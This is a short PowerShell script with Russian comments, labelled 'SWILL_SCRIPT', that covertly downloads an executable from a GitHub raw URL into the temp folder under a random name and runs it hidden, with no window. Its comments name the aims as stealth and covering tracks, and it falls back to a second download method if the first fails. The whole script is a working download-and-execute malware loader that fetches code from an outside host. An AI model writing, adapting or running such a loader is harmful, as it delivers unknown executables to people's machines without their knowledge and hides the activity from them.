# SWILL_SCRIPT v1.0
# Скрытное скачивание и выполнение файла

# URL-адрес целевого файла
$url = "https://github.com/zohovdana2305-star/asddasd/raw/refs/heads/main/suspend-3.2.1.exe"  # Замените на вашу ссылку

# Путь для сохранения во временной папке с псевдослучайным именем
$tempDir = [System.IO.Path]::GetTempPath()
$randomName = -join ((65..90) + (97..122) | Get-Random -Count 12 | ForEach-Object { [char]$_ })
$outputPath = Join-Path $tempDir "$randomName.exe"

# Отключение прогресс-бара для ускорения и скрытности
$ProgressPreference = 'SilentlyContinue'

# Скачивание файла с помощью WebClient (без сохранения в кэш)
try {
    $webClient = New-Object System.Net.WebClient
    $webClient.DownloadFile($url, $outputPath)
} catch {
    # Если WebClient не сработал — используем Invoke-WebRequest как запасной вариант
    Invoke-WebRequest -Uri $url -OutFile $outputPath -UseBasicParsing
}

# Проверка, что файл существует и не пустой
if (Test-Path $outputPath -PathType Leaf) {
    $fileSize = (Get-Item $outputPath).Length
    if ($fileSize -gt 0) {
        # Запуск файла скрытно (без окна, без вывода)
        $startInfo = New-Object System.Diagnostics.ProcessStartInfo
        $startInfo.FileName = $outputPath
        $startInfo.WindowStyle = [System.Diagnostics.ProcessWindowStyle]::Hidden
        $startInfo.CreateNoWindow = $true
        $startInfo.UseShellExecute = $false
        $process = New-Object System.Diagnostics.Process
        $process.StartInfo = $startInfo
        $process.Start() | Out-Null
    }
}

# Очистка переменных, содержащих пути (опционально — для заметания следов)
Remove-Variable url, tempDir, randomName, outputPath, webClient, startInfo, process -ErrorAction SilentlyContinue

# Метка SWILL: EXEC_COMPLETE_20260926
